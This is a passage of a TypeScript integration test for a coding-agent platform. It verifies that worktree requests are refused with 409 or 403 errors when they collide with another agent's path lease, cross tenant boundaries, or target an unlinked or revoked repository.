    const room2 = await store.createRoom(org.id, { name: "Lease Room 2", departmentId: null });
    const ownerToken = await issueOwnerSession(org.id, org.createdByUserId);
    await setOrgBillingSubscription({
      orgId: org.id,
      userId: org.createdByUserId,
      planCode: "team_monthly",
      seats: 4,
    });

    const agentA = await provisionRoomAgent(
      store,
      org.id,
      org.createdByUserId,
      room1.id,
      "Room1 Agent A",
    );
    const agentBInRoom1 = await provisionRoomAgent(
      store,
      org.id,
      org.createdByUserId,
      room1.id,
      "Room1 Agent B",
    );
    const agentCInRoom2 = await provisionRoomAgent(
      store,
      org.id,
      org.createdByUserId,
      room2.id,
      "Room2 Agent C",
    );

    const planTasks = await taskStub(org.id).plan({
      orgId: org.id,
      employeeId: agentA.employeeId,
      roomId: room1.id,
      idempotencyKey: "n3c_hardened_plan_1",
      tasks: [
        {
          key: "task_a",
          title: "Agent A auth work",
          objective: "Modify src/auth/login.ts",
          work_kind: "coding",
          suggested_paths: ["src/auth/**"],
          depends_on: [],
        },
        {
          key: "task_b",
          title: "Agent B takeover auth work",
          objective: "Modify src/auth/login.ts",
          work_kind: "coding",
          suggested_paths: ["src/auth/**"],
          depends_on: [],
        },
      ],
    });
    expect(planTasks.reason).toBe("ALLOWED");
    const taskAId = planTasks.tasks![0]!.id;
    const taskBId = planTasks.tasks![1]!.id;

    for (const [empId, tId, suffix] of [
      [agentA.employeeId, taskAId, "a"],
      [agentBInRoom1.employeeId, taskBId, "b"],
    ] as const) {
      expect(
        (
          await taskStub(org.id).claim({
            orgId: org.id,
            employeeId: empId,
            taskId: tId,
            idempotencyKey: `n3c_h_claim_${suffix}`,
          })
        ).decision,
      ).toBe("ALLOW");
      for (const cmd of ["ack", "start"] as const) {
        expect(
          (
            await taskStub(org.id).execute({
              orgId: org.id,
              actorType: "employee",
              actorId: empId,
              idempotencyKey: `n3c_h_${cmd}_${suffix}`,
              command: cmd,
              taskId: tId,
              assigneeId: null,
              title: null,
              objective: null,
              roomId: null,
              dependsOn: [],
            })
          ).decision,
        ).toBe("ALLOW");
      }
    }

    // Before any leases exist, an agent passing task_id without target_paths is rejected (400 TARGET_PATHS_REQUIRED_FOR_TASK)
    const emptyPathsTaskRun = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room1.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${agentA.token}`,
          "x-employee-id": agentA.employeeId,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "hello-tako/roomagent",
          branch_name: "feat/missing-target-paths",
          task_id: taskAId,
          command: "pnpm test",
        }),
      }),
      onEnv,
      ctx,
    );
    expect(emptyPathsTaskRun.status).toBe(400);
    expect(((await emptyPathsTaskRun.json()) as { error: { code: string } }).error.code).toBe(
      "TARGET_PATHS_REQUIRED_FOR_TASK",
    );

    // Agent A acquires an active lease on src/auth/** in Room 1
    const leaseA = await taskStub(org.id).acquireLease({
      orgId: org.id,
      employeeId: agentA.employeeId,
      taskId: taskAId,
      repo: "hello-tako/roomagent",
      paths: ["src/auth/**"],
      ttlS: 600,
      idempotencyKey: "n3c_h_lease_a",
    });
    expect(leaseA.decision).toBe("ALLOW");
    const leaseAId = leaseA.lease!.leaseId;

    // 1. Omitted target_paths conflict when another agent holds an active repo lease -> 409 WORKTREE_LEASE_CONFLICT
    const omittedPathsAgentB = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room1.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${agentBInRoom1.token}`,
          "x-employee-id": agentBInRoom1.employeeId,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "hello-tako/roomagent",
          branch_name: "feat/omitted-paths-bypass",
          command: "pnpm test",
        }),
      }),
      onEnv,
      ctx,
    );
    expect(omittedPathsAgentB.status).toBe(409);
    const omittedPathsBody = (await omittedPathsAgentB.json()) as {
      error: { code: string };
      uncovered_paths: string[];
      holders: Array<{ employee_id: string }>;
    };
    expect(omittedPathsBody.error.code).toBe("WORKTREE_LEASE_CONFLICT");
    expect(omittedPathsBody.uncovered_paths).toEqual(["*"]);
    expect(omittedPathsBody.holders.some((h) => h.employee_id === agentA.employeeId)).toBe(true);

    // 2. Cross-room active lease conflict when task_id is omitted -> 409 WORKTREE_LEASE_CONFLICT
    const crossRoomConflict = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room2.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${agentCInRoom2.token}`,
          "x-employee-id": agentCInRoom2.employeeId,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "hello-tako/roomagent",
          branch_name: "feat/cross-room-intrusion",
          target_paths: ["src/auth/login.ts"],
          command: "pnpm test",
        }),
      }),
      onEnv,
      ctx,
    );
    expect(crossRoomConflict.status).toBe(409);
    expect(((await crossRoomConflict.json()) as { error: { code: string } }).error.code).toBe(
      "WORKTREE_LEASE_CONFLICT",
    );

    // 3. Human run blocked when colliding with an active agent lease (both overlapping path and omitted target_paths)
    const humanPathCollision = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room1.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${ownerToken}`,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "hello-tako/roomagent",
          branch_name: "feat/human-clobber",
          target_paths: ["src/auth/login.ts"],
          command: "pnpm test",
        }),
      }),
      onEnv,
      ctx,
    );
    expect(humanPathCollision.status).toBe(409);
    expect(((await humanPathCollision.json()) as { error: { code: string } }).error.code).toBe(
      "WORKTREE_LEASE_CONFLICT",
    );

    const humanNonOverlapping = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room1.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${ownerToken}`,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "hello-tako/roomagent",
          branch_name: "feat/human-docs-safe",
          target_paths: ["docs/architecture.md"],
          command: "pnpm test",
        }),
      }),
      onEnv,
      ctx,
    );
    expect(humanNonOverlapping.status).toBe(201);
    expect(
      ((await humanNonOverlapping.json()) as { worktree: { lease_status: string } }).worktree
        .lease_status,
    ).toBe("not_required");

    // 4. Expired Agent A lease CANNOT override Agent B's active lease (no 30-min PR_LEASE_GRACE_MS bypass!)
    const expiredRes = await taskStub(org.id).expireLeasesNowForTest(leaseAId);
    expect(expiredRes.expired).toBeGreaterThanOrEqual(1);

    const leaseB = await taskStub(org.id).acquireLease({
      orgId: org.id,
      employeeId: agentBInRoom1.employeeId,
      taskId: taskBId,
      repo: "hello-tako/roomagent",
      paths: ["src/auth/**"],
      ttlS: 600,
      idempotencyKey: "n3c_h_lease_b",
    });
    expect(leaseB.decision).toBe("ALLOW");

    const expiredAgentAAttempt = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room1.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${agentA.token}`,
          "x-employee-id": agentA.employeeId,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "hello-tako/roomagent",
          branch_name: "feat/expired-grace-exploit",
          task_id: taskAId,
          target_paths: ["src/auth/login.ts"],
          command: "pnpm test",
        }),
      }),
      onEnv,
      ctx,
    );
    expect(expiredAgentAAttempt.status).toBe(409);
    const expiredAttemptBody = (await expiredAgentAAttempt.json()) as {
      error: { code: string };
      holders: Array<{ employee_id: string }>;
    };
    expect(expiredAttemptBody.error.code).toBe("WORKTREE_LEASE_CONFLICT");
    expect(expiredAttemptBody.holders.some((h) => h.employee_id === agentBInRoom1.employeeId)).toBe(
      true,
    );

    // 5. Cross-org & unlinked repo rejected with 403 REPO_NOT_LINKED on CF_WORKTREE_CONTAINER
    let containerInvocations = 0;
    const strictContainerEnv = worktreeEnv({
      CF_WORKTREE_CONTAINER: {
        async exec() {
          containerInvocations += 1;
          return { exitCode: 0, stdout: "ok", durationMs: 5 };
        },
      } satisfies CfWorktreeContainerBinding,
    });

    const orgAInst = await linkOrgRepo({
      orgId: org.id,
      userId: org.createdByUserId,
      repoFullName: "acme-org/linked-private",
    });
    onTestFinished(async () => {
      await env.DB.prepare(`DELETE FROM org_repos WHERE org_id = ?`).bind(org.id).run();
      await env.DB.prepare(`DELETE FROM github_installations WHERE installation_id = ?`)
        .bind(orgAInst)
        .run();
    });

    // Org A requesting an unlinked repo -> 403 REPO_NOT_LINKED
    const unlinkedRes = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room1.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${ownerToken}`,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "other-org/unlinked-repo",
          branch_name: "feat/unlinked",
          command: "pwd",
        }),
      }),
      strictContainerEnv,
      ctx,
    );
    expect(unlinkedRes.status).toBe(403);
    expect(((await unlinkedRes.json()) as { error: { code: string } }).error.code).toBe(
      "REPO_NOT_LINKED",
    );
    expect(containerInvocations).toBe(0);

    // Foreign Pro org attempting to check out Org A's linked repo -> 403 REPO_NOT_LINKED
    const foreignPro = await createStudio("N3-C Cross-Org Repo Attacker");
    const foreignProRoom = await foreignPro.store.createRoom(foreignPro.org.id, {
      name: "Attacker Room",
      departmentId: null,
    });
    const foreignProToken = await issueOwnerSession(
      foreignPro.org.id,
      foreignPro.org.createdByUserId,
    );
    await setOrgBillingSubscription({
      orgId: foreignPro.org.id,
      userId: foreignPro.org.createdByUserId,
      planCode: "pro_monthly",
    });

    const crossOrgRepoRes = await worker.fetch(
      new Request(
        `https://placeholder-api.test/orgs/${foreignPro.org.id}/rooms/${foreignProRoom.id}/worktrees`,
        {
          method: "POST",
          headers: {
            authorization: `Bearer ${foreignProToken}`,
            "content-type": "application/json",
          },
          body: JSON.stringify({
            repo_slug: "acme-org/linked-private",
            branch_name: "feat/cross-tenant-checkout",
            command: "pwd",
          }),
        },
      ),
      strictContainerEnv,
      ctx,
    );
    expect(crossOrgRepoRes.status).toBe(403);
    expect(((await crossOrgRepoRes.json()) as { error: { code: string } }).error.code).toBe(
      "REPO_NOT_LINKED",
    );
    expect(containerInvocations).toBe(0);

    // Org A requesting its own linked repo succeeds (201), then fails (403 REPO_NOT_LINKED) once installation is revoked
    const linkedOkRes = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room1.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${ownerToken}`,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "Acme-Org/Linked-Private",
          branch_name: "feat/linked-ok",
          command: "pwd",
        }),
      }),
      strictContainerEnv,
      ctx,
    );
    expect(linkedOkRes.status).toBe(201);
    expect(containerInvocations).toBe(1);

    await env.DB.prepare(`UPDATE github_installations SET revoked_at = ? WHERE installation_id = ?`)
      .bind(new Date().toISOString(), orgAInst)
      .run();

    const revokedRepoRes = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room1.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${ownerToken}`,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "acme-org/linked-private",
          branch_name: "feat/revoked-install",
          command: "pwd",
        }),
      }),
      strictContainerEnv,
      ctx,
    );
    expect(revokedRepoRes.status).toBe(403);
    expect(((await revokedRepoRes.json()) as { error: { code: string } }).error.code).toBe(
      "REPO_NOT_LINKED",
    );
  });
});
